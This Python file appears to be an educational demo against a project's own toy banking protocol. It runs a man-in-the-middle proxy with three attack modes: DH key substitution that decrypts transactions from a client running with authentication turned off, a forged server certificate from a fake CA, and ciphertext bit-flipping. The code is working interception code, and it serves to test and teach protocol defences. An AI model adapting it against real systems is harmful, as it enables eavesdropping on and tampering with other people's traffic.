"""
ATTACK DEMO: Man-in-the-Middle between the client and the server.
The proxy listens on port 5001 and relays to the real server on port 5000.

Modes:
  replace-dh : swap the server's DH public key A for the attacker's own g^m.
               - normal client: signature check fails -> handshake aborted
               - client --insecure (no PKI, like unauthenticated DH): the attacker
                 ends up with BOTH session keys and reads every transaction
  fake-cert  : present a fake "Legacy Bank Mainframe" certificate from a fake CA,
               and sign the DH key with the attacker's own RSA key
  flip       : relay honestly but flip one bit of the first encrypted transaction

Run (from the project folder, with server.py running):
  python attacks/mitm_proxy.py --mode replace-dh      then   python client.py --port 5001
"""
import argparse
import os
import socket
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import config as C                                                        # noqa: E402
from pki import make_cert                                                 # noqa: E402
from primitives import dh, rsa                                            # noqa: E402
from protocol import recv_json, send_json, transcript, derive_channel     # noqa: E402

LISTEN_PORT = 5001


def log(msg):
    print(f"[MITM] {msg}", flush=True)


def full_mitm_handshake(cli, srv, hello):
    """Attacker runs one DH exchange with the client and a separate one with the server."""
    epoch = hello["epoch"]
    send_json(srv, hello)
    sh = recv_json(srv)
    A_real = sh["dh_pub"]
    m1 = dh.generate_private()
    A_fake = format(dh.public_from_private(m1), "x")
    log(f"Intercepted server DH key A = {A_real[:16]}...  replaced with g^m = {A_fake[:16]}...")
    send_json(cli, dict(sh, dh_pub=A_fake))                   # signature left unchanged (cannot re-sign)

    kex = recv_json(cli)                                       # client accepted the fake key?
    B = kex["dh_pub"]
    k_client = dh.shared_secret(int(B, 16), m1)                # = B^m = g^(b*m)
    ch_c = derive_channel(k_client, hello["nonce_c"], sh["nonce_s"],
                          transcript(hello["client_id"], hello["nonce_c"], sh["nonce_s"], A_fake, epoch),
                          B, epoch, "server")
    m2 = dh.generate_private()
    B_fake = format(dh.public_from_private(m2), "x")
    send_json(srv, {"type": "client_kex", "dh_pub": B_fake})
    k_server = dh.shared_secret(int(A_real, 16), m2)           # = A^m = g^(a*m)
    ch_s = derive_channel(k_server, hello["nonce_c"], sh["nonce_s"],
                          transcript(hello["client_id"], hello["nonce_c"], sh["nonce_s"], A_real, epoch),
                          B_fake, epoch, "client")
    log(f"Client accepted the fake key! Key with client: {ch_c.fingerprint}, key with server: {ch_s.fingerprint}")
    return ch_c, ch_s


def handle(cli, mode):
    srv = socket.create_connection((C.HOST, C.PORT))
    with srv:
        hello = recv_json(cli)
        log(f"client_hello from '{hello['client_id']}' intercepted")

        if mode == "fake-cert":
            fake_ca_pub, fake_ca_priv = rsa.generate_keypair(2048)
            att_pub, att_priv = rsa.generate_keypair(2048)
            fake_cert = make_cert(C.SERVER_NAME, "server", att_pub, C.CA_NAME, fake_ca_priv, serial=666)
            log("Forged certificate for 'Legacy Bank Mainframe' issued by a fake 'Legacy Bank Root CA'")
            m = dh.generate_private()
            A = format(dh.public_from_private(m), "x")
            nonce_s = os.urandom(16).hex()
            sig = rsa.sign(att_priv, transcript(hello["client_id"], hello["nonce_c"], nonce_s, A, hello["epoch"]))
            send_json(cli, {"type": "server_hello", "nonce_s": nonce_s, "dh_pub": A,
                            "cert": fake_cert, "sig": sig.hex(), "epoch": hello["epoch"]})
            log("Sent fake server_hello signed with the attacker's own RSA key")
            try:
                recv_json(cli)
                log("Client continued?!")
            except ConnectionError:
                log("Client hung up. Attack FAILED.")
            return

        if mode == "flip":
            send_json(srv, hello)
            send_json(cli, recv_json(srv))
            send_json(srv, recv_json(cli))
            rec = recv_json(cli)
            ct = bytearray.fromhex(rec["ct"])
            ct[10] ^= 0x01
            rec["ct"] = ct.hex()
            log(f"Flipped 1 bit in the encrypted transaction (byte 10) and forwarded it")
            send_json(srv, rec)
            reply = recv_json(srv)
            log(f"Server answered: {reply.get('reason', reply.get('type'))}")
            send_json(cli, reply)
            return

        # replace-dh
        try:
            ch_c, ch_s = full_mitm_handshake(cli, srv, hello)
        except ConnectionError:
            log("Client hung up after seeing the swapped key. Attack FAILED - no key, no data.")
            return
        while True:
            try:
                msg = recv_json(cli)
            except ConnectionError:
                log("Session over.")
                return
            if msg.get("type") == "client_hello":
                ch_c, ch_s = full_mitm_handshake(cli, srv, msg)
                continue
            plain = ch_c.open(msg)
            log(f"DECRYPTED transaction: {plain['tx']['payload']}")
            send_json(srv, ch_s.seal(plain))
            send_json(cli, ch_c.seal(ch_s.open(recv_json(srv))))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=["replace-dh", "fake-cert", "flip"], default="replace-dh")
    args = ap.parse_args()
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((C.HOST, LISTEN_PORT))
        s.listen(1)
        log(f"Attacker proxy on {C.HOST}:{LISTEN_PORT} -> real server {C.HOST}:{C.PORT}  (mode: {args.mode})")
        while True:
            cli, _ = s.accept()
            with cli:
                try:
                    handle(cli, args.mode)
                except (ConnectionError, ValueError, KeyError) as e:
                    log(f"Connection ended: {e}")


if __name__ == "__main__":
    main()
